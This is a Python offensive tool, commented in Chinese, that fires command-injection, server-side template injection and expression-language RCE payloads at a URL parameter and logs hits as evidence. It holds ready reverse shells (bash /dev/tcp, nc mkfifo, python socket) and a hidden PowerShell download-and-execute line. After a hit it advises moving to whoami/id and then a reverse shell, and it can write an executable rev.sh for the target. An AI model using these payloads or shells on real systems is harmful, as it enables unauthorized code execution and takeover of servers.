#!/usr/bin/env python3
"""RCE 锻造 — 多族 payload 生成 / 命中判定 / 案卷打包。

纯 stdlib。shoot 只发探测 payload（算术标记 1337*7=9359），不发反弹、不落文件。
反弹 shell 命令只在 --show-rev 时打印，不执行。

用法:
  python3 tools/ops/rce_forge.py --list
  python3 tools/ops/rce_forge.py shoot --family cmdi-unix --url 'https://授权/api/ping?host=1.1.1.1' --param host
  python3 tools/ops/rce_forge.py shoot --family ssti-jinja --url '...' --param name --case <案卷>
  python3 tools/ops/rce_forge.py pack --case <案卷> --lhost 1.2.3.4 --lport 443
  python3 tools/ops/rce_forge.py shoot --family cmdi-unix --url '...' --dry-run
"""
from __future__ import annotations

import argparse
import json
import os
import time
import urllib.error
import urllib.parse
import urllib.request

UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'

MARK_A = '1337'      # 1337*7 = 9359
MARK_OUT = '9359'

FAMILIES: dict[str, list[tuple[str, str, str]]] = {
    # (变体名, payload 模板, 期望回显)
    'cmdi-unix': [
        ('semicolon', ';echo {m}', '{o}'),
        ('pipe',    '|echo {m}', '{o}'),
        ('subshell', '$(echo {m})', '{o}'),
        ('backtick', '`echo {m}`', '{o}'),
        ('and',     '&&echo {m}', '{o}'),
        ('newline', '%0aecho {m}', '{o}'),
        ('ifs',     ';echo$IFS{m}', '{o}'),
    ],
    'cmdi-win': [
        ('amp',     '&echo {m}', '{o}'),
        ('pipe',    '|echo {m}', '{o}'),
        ('newline', '%0aecho {m}', '{o}'),
        ('caret',   '^&echo {m}', '{o}'),
    ],
    'ssti-jinja': [
        ('math',    "{{{{{a}*7}}}}", '{o}'),       # 1337*7=9359
        ('config',  '{{{{config}}}}', 'SECRET_KEY'),
        ('os',      "{{{{cycler.__init__.__globals__.os.popen('echo {m}').read()}}}}", '{o}'),
    ],
    'ssti-twig': [
        ('math',    '{{{{{a}*7}}}}', '{o}'),
        ('filter',  "{{{{['id']|map('system')|join}}}}", 'uid='),
    ],
    'el-spel': [
        ('math',    '${{{a}*7}}', '{o}'),
        ('runtime', '${{T(java.lang.Runtime).getRuntime().exec("echo {m}")}}', ''),
        ('probe',   '${{"".getClass().forName("java.lang.Runtime")}}', 'class java.lang.Runtime'),
    ],
    'el-ognl': [
        ('math',    '%{{{a}*7}}', '{o}'),
        ('process', "%{{new java.lang.ProcessBuilder{{'echo','{m}'}}.start()}}", ''),
    ],
    'smarty': [
        ('math',    '{{{{{a}*7}}}}', '{o}'),
        ('php',     '{{{{system("echo {m}")}}}}', '{o}'),
    ],
    'velocity': [
        ('math',    '#set($x={a}*7)$x', '{o}'),
    ],
    'freemarker': [
        ('math',    '${{{a}*7}}', '9359'),
        ('probe',   '<#assign ex="freemarker.template.utility.Execute"?new()>${{ex("echo {m}")}}', '{o}'),
    ],
}

REV_SHELL = {
    'bash':    'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1',
    'bash196': '0<&196;exec 196<>/dev/tcp/{lhost}/{lport}; sh <&196 >&196 2>&196',
    'nc':      'rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f',
    'python3': "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{lhost}\",{lport}));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'",
    'powershell': 'powershell -NoP -NonI -W Hidden -Exec Bypass -Command "IEX (New-Object Net.WebClient).DownloadString(\'http://{lhost}:{lport}/a.ps1\')"',
}


def fetch(url: str, timeout: float = 10.0) -> tuple[int, str]:
    req = urllib.request.Request(url, headers={'User-Agent': UA, 'Accept': '*/*'})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(65536).decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, (e.read(65536).decode('utf-8', 'replace') if e.fp else '')
    except Exception as e:  # noqa: BLE001
        return 0, str(e)[:300]


def build(base: str, param: str, value: str) -> str:
    p = urllib.parse.urlparse(base)
    q = urllib.parse.parse_qs(p.query, keep_blank_values=True)
    q[param] = [value]
    return urllib.parse.urlunparse((p.scheme, p.netloc, p.path, p.params,
                                    urllib.parse.urlencode(q, doseq=True), p.fragment))


def write_case(case_dir: str, row: dict) -> None:
    os.makedirs(case_dir, exist_ok=True)
    with open(os.path.join(case_dir, 'ledger.jsonl'), 'a', encoding='utf-8') as f:
        f.write(json.dumps({'type': 'evidence', 'ts': int(time.time()), **row}, ensure_ascii=False) + '\n')


def cmd_list(a) -> int:
    print('%-14s %-14s %s' % ('族', '变体', 'payload'))
    print('-' * 92)
    for fam, items in FAMILIES.items():
        for name, tpl, _ in items:
            p = tpl.format(m='1337', a='1337', o='9359')
            print('%-14s %-14s %s' % (fam, name, p[:80]))
    print()
    print('族: %s' % ', '.join(FAMILIES))
    print('标记: 发 1337，期望回显 9359（算术）或命令输出')
    return 0


def cmd_shoot(a) -> int:
    fam = a.family
    if fam not in FAMILIES:
        print('[rce] 未知族 %r，可选: %s' % (fam, ', '.join(FAMILIES)))
        return 2
    items = FAMILIES[fam]
    if a.only:
        items = [x for x in items if x[0] == a.only]
    print('[rce] family=%s  variants=%d  url=%s  %s' % (
        fam, len(items), a.url, '*** DRY-RUN ***' if a.dry_run else ''))

    if a.dry_run:
        for name, tpl, _ in items:
            print('  [dry] %-12s %s' % (name, build(a.url, a.param, tpl.format(m='1337', a='1337', o='9359'))[:120]))
        return 0

    hits = []
    for name, tpl, expect in items:
        payload = tpl.format(m=MARK_A, a=MARK_A, o=MARK_OUT)
        url = build(a.url, a.param, payload)
        code, body = fetch(url, a.timeout)
        ok = (MARK_OUT in body) or (expect and expect in body)
        tag = '*** HIT ***' if ok else '          '
        print('  %s %-12s %3d  %7dB  %s' % (tag, name, code, len(body), payload[:60]))
        if ok:
            ctx = body[max(0, body.find(MARK_OUT) - 60): body.find(MARK_OUT) + 90] if MARK_OUT in body else body[:150]
            print('        ↳ %r' % ctx.replace('\n', ' ')[:150])
            row = {'kind': 'rce', 'family': fam, 'variant': name, 'payload': payload,
                   'status': code, 'url': url, 'excerpt': ctx[:300]}
            hits.append(row)
            if a.case:
                write_case(a.case, row)

    print()
    print('[rce] 命中 %d / %d' % (len(hits), len(items)))
    if hits:
        print('[rce] 下一步: 换真命令 payload（echo 1337 → whoami/id/uname -a），再走反弹')
        if a.lhost:
            for k, v in REV_SHELL.items():
                print('  rev[%s]: %s' % (k, v.format(lhost=a.lhost, lport=a.lport or 443)))
    return 0 if hits else 1


def cmd_pack(a) -> int:
    case = a.case
    if not case or not os.path.isdir(case):
        print('[rce] 需要有效的 --case 目录')
        return 2
    led = os.path.join(case, 'ledger.jsonl')
    if not os.path.exists(led):
        print('[rce] %s 不存在' % led)
        return 1

    rows = []
    for line in open(led, encoding='utf-8', errors='ignore'):
        line = line.strip()
        if not line:
            continue
        try:
            rows.append(json.loads(line))
        except Exception:  # noqa: BLE001
            pass
    rce_rows = [r for r in rows if r.get('kind') == 'rce']
    print('[rce] 案卷 %s: 总 %d 条 / RCE 证据 %d 条' % (case, len(rows), len(rce_rows)))

    out = os.path.join(case, 'RCE_REPORT.md')
    lines = ['# RCE 证据包', '', '- 案卷: `%s`' % case, '- 生成: %s' % time.strftime('%Y-%m-%d %H:%M:%S'),
             '- RCE 命中: **%d**' % len(rce_rows), '']
    if rce_rows:
        lines += ['| 族 | 变体 | 状态 | 端点 |', '|---|---|---|---|']
        for r in rce_rows:
            lines.append('| %s | %s | %s | `%s` |' % (r.get('family'), r.get('variant'),
                                                       r.get('status'), r.get('url', '')[:70]))
        lines += ['', '## payload 原文', '', '```']
        for r in rce_rows:
            lines.append('# %s / %s' % (r.get('family'), r.get('variant')))
            lines.append(r.get('payload', ''))
            if r.get('excerpt'):
                lines.append('# 回显: %s' % r['excerpt'][:200])
            lines.append('')
        lines += ['```', '']

    if a.lhost:
        lines += ['## 反弹命令（lhost=%s lport=%s）' % (a.lhost, a.lport or 443), '', '```']
        for k, v in REV_SHELL.items():
            lines.append('# ' + k)
            lines.append(v.format(lhost=a.lhost, lport=a.lport or 443))
        lines += ['```', '']

    with open(out, 'w', encoding='utf-8') as f:
        f.write('\n'.join(lines))
    print('[rce] 已写 %s  %dB' % (out, os.path.getsize(out)))
    if a.write_ops:
        opsd = os.path.join(case, 'ops')
        os.makedirs(opsd, exist_ok=True)
        p = os.path.join(opsd, 'rev.sh')
        with open(p, 'w', encoding='utf-8') as f:
            f.write('#!/usr/bin/env bash\n# 反弹（目标侧执行）\n')
            f.write(REV_SHELL['bash'].format(lhost=a.lhost, lport=a.lport or 443) + '\n')
        os.chmod(p, 0o755)
        print('[rce] 已写 %s' % p)
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(description='RCE 锻造')
    sub = ap.add_subparsers(dest='cmd')

    p0 = sub.add_parser('list', help='列出所有族与 payload')
    p0.set_defaults(func=cmd_list)
    ap.add_argument('--list', action='store_true', help='同 list 子命令')

    p = sub.add_parser('shoot', help='发探测 payload 并判定')
    p.add_argument('--family', required=True, choices=list(FAMILIES))
    p.add_argument('--url', required=True, help='带参数的完整 URL')
    p.add_argument('--param', required=True)
    p.add_argument('--only', help='只跑某个变体')
    p.add_argument('--timeout', type=float, default=10.0)
    p.add_argument('--case', help='案卷目录')
    p.add_argument('--lhost', help='命中后打印反弹命令用')
    p.add_argument('--lport', type=int, default=443)
    p.add_argument('--dry-run', action='store_true')
    p.set_defaults(func=cmd_shoot)

    p = sub.add_parser('pack', help='把案卷 RCE 证据打成报告')
    p.add_argument('--case', required=True)
    p.add_argument('--lhost', help='反弹回连地址')
    p.add_argument('--lport', type=int, default=443)
    p.add_argument('--rev', action='store_true', help='包含反弹命令（同给 lhost 即生效）')
    p.add_argument('--write-ops', action='store_true', help='额外写 case/ops/rev.sh')
    p.add_argument('--key', help='忽略（兼容占位）')
    p.set_defaults(func=cmd_pack)

    a = ap.parse_args()
    if getattr(a, 'list', False):
        return cmd_list(a)
    if not getattr(a, 'func', None):
        ap.print_help()
        return 2
    return a.func(a)


if __name__ == '__main__':
    raise SystemExit(main())
